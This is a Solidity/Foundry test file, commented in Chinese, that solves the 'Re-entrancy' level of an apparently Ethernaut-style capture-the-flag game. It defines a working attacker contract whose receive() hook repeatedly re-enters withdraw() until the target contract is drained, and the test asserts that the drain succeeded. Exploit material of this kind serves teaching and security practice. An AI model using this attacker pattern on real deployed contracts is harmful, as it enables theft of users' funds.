// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";

// 0.6 合约 → 只声明接口，用字节码部署
interface IReentrance {
    function donate(address _to) external payable;
    function withdraw(uint256 _amount) external;
    function balances(address) external view returns (uint256);
}

interface IReentranceFactory {
    function createInstance(address _player) external payable returns (address);
    function validateInstance(address payable _instance, address _player) external view returns (bool);
}

// 攻击者：收到钱就再提一次（只要合约余额还够再提一笔）
contract ReentranceAttacker {
    IReentrance public target;

    constructor(IReentrance _target) payable {
        target = _target;
    }

    receive() external payable {
        uint256 bal = target.balances(address(this)); // 还没被扣账 → 仍是原值
        if (address(target).balance >= bal && bal > 0) {
            target.withdraw(bal); // 重入！
        }
    }

    function attack() public payable {
        target.donate{value: msg.value}(address(this)); // 先给自己记账
        target.withdraw(target.balances(address(this))); // 首次提款，引爆循环
    }
}

// Level 10: Re-entrancy
// withdraw 先转账后扣账 → receive 重入反复提款，直到合约被抽干
// 与老板的 VulnerableBank PoC 同款漏洞；区别：失败分支用 if 不回滚
contract Level10_Reentrance_Test is Test {
    address public player = makeAddr("player");
    IReentranceFactory public factory;
    IReentrance public instance;

    function setUp() public {
        bytes memory code = vm.getCode("src/levels/ReentranceFactory.sol:ReentranceFactory");
        address addr;
        assembly {
            addr := create(0, add(code, 0x20), mload(code))
        }
        require(addr != address(0), "deploy factory failed");
        factory = IReentranceFactory(addr);
        instance = IReentrance(factory.createInstance{value: 0.001 ether}(player));
        assertEq(address(instance).balance, 0.001 ether, "seed balance");
    }

    function test_Solve() public {
        // donate 0.001 = 种子金额：循环正好把种子钱也抽干
        ReentranceAttacker attacker = new ReentranceAttacker{value: 0.001 ether}(instance);
        vm.prank(address(attacker)); // 让攻击者自己出钱（否则 value 从测试合约出）
        attacker.attack{value: 0.001 ether}();

        // 合约被抽干；攻击者拿走自己的 0.001 + 种子 0.001
        assertEq(address(instance).balance, 0, "contract not drained");
        assertEq(address(attacker).balance, 0.002 ether, "attacker should hold 0.002");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 10 not cleared"
        );
    }
}
